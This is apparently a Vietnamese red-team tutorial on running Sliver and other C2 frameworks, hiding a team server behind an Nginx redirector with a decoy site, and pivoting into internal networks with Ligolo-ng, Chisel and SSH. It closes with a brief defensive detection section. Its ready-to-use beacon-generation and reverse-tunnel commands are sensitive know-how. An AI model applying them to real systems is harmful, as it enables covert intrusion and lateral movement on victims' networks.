---
description: "Vận hành Command & Control (C2) Frameworks (Sliver, Havoc, Mythic), thiết lập hạ tầng Redirector/HTTPS và kỹ thuật Pivoting/Tunneling mạng nội bộ (Ligolo-ng, Chisel, SSH)."
---

# C2 Frameworks & Pivoting

Một C2 Framework hiện đại giúp quản lý đồng thời nhiều phiên kết nối, hỗ trợ mã hóa đường truyền, nạp công cụ trực tiếp trên bộ nhớ và cung cấp khả năng định tuyến lưu lượng vào sâu bên trong các vùng mạng nội bộ không có Internet.

---

## 1. So sánh Các C2 Frameworks Phổ biến

| Framework | Ngôn ngữ lõi | Giao thức hỗ trợ | Điểm mạnh nổi bật |
| :--- | :--- | :--- | :--- |
| **Sliver** (BishopFox) | Go | mTLS, WireGuard, HTTP(S), DNS | Mã nguồn mở mạnh mẽ, hỗ trợ sẵn `execute-assembly`, `sideload`, BOF, chế độ *Session* (tức thời) và *Beacon* (bất đồng bộ). |
| **Havoc** | C++ / Go | HTTP(S), SMB | Giao diện trực quan, hỗ trợ Sleep Obfuscation (Ekko/Zilean), Indirect Syscalls và hệ sinh thái BOF phong phú. |
| **Mythic** | Python / Go / React | HTTP(S), WebSocket, SMB, TCP | Kiến trúc module hóa cao, hỗ trợ đa nền tảng (Windows, Linux, macOS) và ghi log tác chiến chi tiết phục vụ báo cáo. |
| **Cobalt Strike** | Java / C | HTTP(S), DNS, SMB, TCP | Tiêu chuẩn công nghiệp với **Malleable C2 Profile** tùy biến sâu lưu lượng mạng và bộ nhớ. |

---

## 2. Thiết lập HTTP/HTTPS Redirector với Nginx

Redirector đóng vai trò như một **Reverse Proxy thông minh**: chỉ chuyển tiếp các request khớp với đặc điểm của Beacon (đường dẫn URI bí mật, `User-Agent` hoặc Custom Header) về Team Server, đồng thời đẩy mọi truy cập quét từ bên ngoài (Blue Team, Shodan, Censys) sang một trang web hợp lệ (Decoy Site):

```nginx
server {
    listen 443 ssl;
    server_name cdn.target-support.com;

    ssl_certificate /etc/letsencrypt/live/[cdn.target-support.com/fullchain.pem](https://cdn.target-support.com/fullchain.pem);
    ssl_certificate_key /etc/letsencrypt/live/[cdn.target-support.com/privkey.pem](https://cdn.target-support.com/privkey.pem);

    # Chỉ chuyển tiếp các request đi vào đường dẫn API giả lập của C2
    location ~ ^/api/v2/(telemetry|sync|updates)/ {
        proxy_pass [https://10.99.0.10:8443](https://10.99.0.10:8443);
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_ssl_verify off;
    }

    # Mọi truy cập khác đều bị đẩy về trang tin tức/công nghệ hợp lệ
    location / {
        proxy_pass [https://www.microsoft.com](https://www.microsoft.com);
    }
}
```

---

## 3. Quy trình Vận hành Nhanh với Sliver C2

```bash
# 1. Khởi động Sliver Server và bật Listener HTTPS / mTLS
sliver > https -l 8443 -d cdn.target-support.com
sliver > mtls -l 8888

# 2. Tạo Beacon HTTPS cho Windows (kèm thời gian nghỉ 60s, độ lệch 30%)
sliver > generate beacon --http [https://cdn.target-support.com](https://cdn.target-support.com) --os windows --arch amd64 --seconds 60 --jitter 30 --save /tmp/update.exe

# 3. Khi Beacon kết nối về, tương tác và chuyển sang chế độ Session thời gian thực
sliver > beacons
sliver > use <BEACON_ID>
sliver (beacon) > interactive

# 4. Chạy công cụ .NET trực tiếp trên bộ nhớ (không chạm ổ đĩa)
sliver (session) > execute-assembly /opt/tools/Seatbelt.exe -group=system
```

---

## 4. Pivoting & Network Tunneling (`T1090`, `T1572`)

Khi máy nạn nhân đầu tiên (**Jump Host / Edge Server**) có 2 card mạng — một card kết nối ra ngoài và một card nối vào mạng nội bộ cô lập (`10.10.20.0/24`) — Red Team thiết lập đường hầm để đưa toàn bộ công cụ trên máy tấn công (Nmap, Impacket, NetExec, BloodHound) truy cập thẳng vào dải mạng bên trong.

### 4.1. Ligolo-ng (Định tuyến qua Giao diện Mạng Ảo `TUN` — Khuyên dùng)
**Ligolo-ng** tạo một card mạng ảo (`ligolo`) ngay trên máy tấn công Linux, cho phép định tuyến trực tiếp gói tin IP mà **không cần cấu hình `proxychains`** và hỗ trợ cả giao thức ICMP (`ping`) lẫn quét SYN tốc độ cao:

```bash
# --- TRÊN MÁY TẤN CÔNG (Linux) ---
# 1. Tạo card mạng ảo ligolo và bật giao diện
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up

# 2. Khởi chạy Ligolo Proxy lắng nghe cổng 11601
./proxy -selfcert -laddr 0.0.0.0:11601

# --- TRÊN MÁY NẠN NHÂN (Windows / Linux) ---
# 3. Kết nối Agent ngược về máy tấn công
.\agent.exe -connect 10.10.14.5:11601 -ignore-cert

# --- QUAY LẠI GIAO DIỆN LIGOLO PROXY ---
# 4. Chọn session vừa kết nối và thêm tuyến đường (Route) tới mạng nội bộ
ligolo-ng » session
ligolo-ng » start
# Mở terminal mới trên máy tấn công và thêm route:
sudo ip route add 10.10.20.0/24 dev ligolo
```

### 4.2. Chisel (Đường hầm SOCKS5 qua HTTP/WebSocket)
Hữu ích khi môi trường mục tiêu chỉ cho phép lưu lượng HTTP/HTTPS đi qua Web Proxy:

```bash
# 1. Trên máy tấn công: mở Chisel Server hỗ trợ Reverse Tunnel
./chisel server -p 8000 --reverse

# 2. Trên máy nạn nhân: mở Reverse SOCKS5 Proxy đẩy về cổng 1080 trên máy tấn công
.\chisel.exe client 10.10.14.5:8000 R:1080:socks

# 3. Trên máy tấn công: cấu hình dòng cuối /etc/proxychains4.conf thành "socks5 127.0.0.1 1080" và chạy lệnh
proxychains4 netexec smb 10.10.20.0/24
```

### 4.3. SSH Port Forwarding (Khi máy trạm có sẵn OpenSSH)
```bash
# Dynamic Port Forwarding (Tạo SOCKS5 Proxy tại cổng 1080 qua máy trung gian)
ssh -N -D 1080 user@10.10.10.15

# Local Port Forwarding (Chuyển cổng 3389 của máy nội bộ 10.10.20.50 về cổng 13389 máy tấn công)
ssh -N -L 13389:10.10.20.50:3389 user@10.10.10.15
```

---

## Góc nhìn Phòng thủ (Blue Team Detection)
* **Dấu hiệu hành vi:**
  * Máy trạm nội bộ duy trì kết nối HTTPS/WebSocket kéo dài bất thường tới một IP/tên miền mới đăng ký (kiểm tra qua **JA3/JA3S TLS Fingerprint** và log Zeek `conn.log` / `ssl.log`).
  * Tiến trình lạ thiết lập kết nối ra ngoài trên các cổng phi tiêu chuẩn (`8000`, `11601`, `8443`) và đồng thời mở hàng loạt kết nối SMB/WinRM/LDAP vào phân đoạn mạng máy chủ (`Sysmon Event ID 3`).
* **Khắc phục:** Áp dụng phân tách mạng (**Micro-segmentation**), chặn máy trạm người dùng kết nối trực tiếp tới các cổng quản trị (`445`, `3389`, `5985`) của phân đoạn Server/DC, và kiểm soát chặt lưu lượng ra Internet qua Proxy có giải mã SSL (TLS Inspection).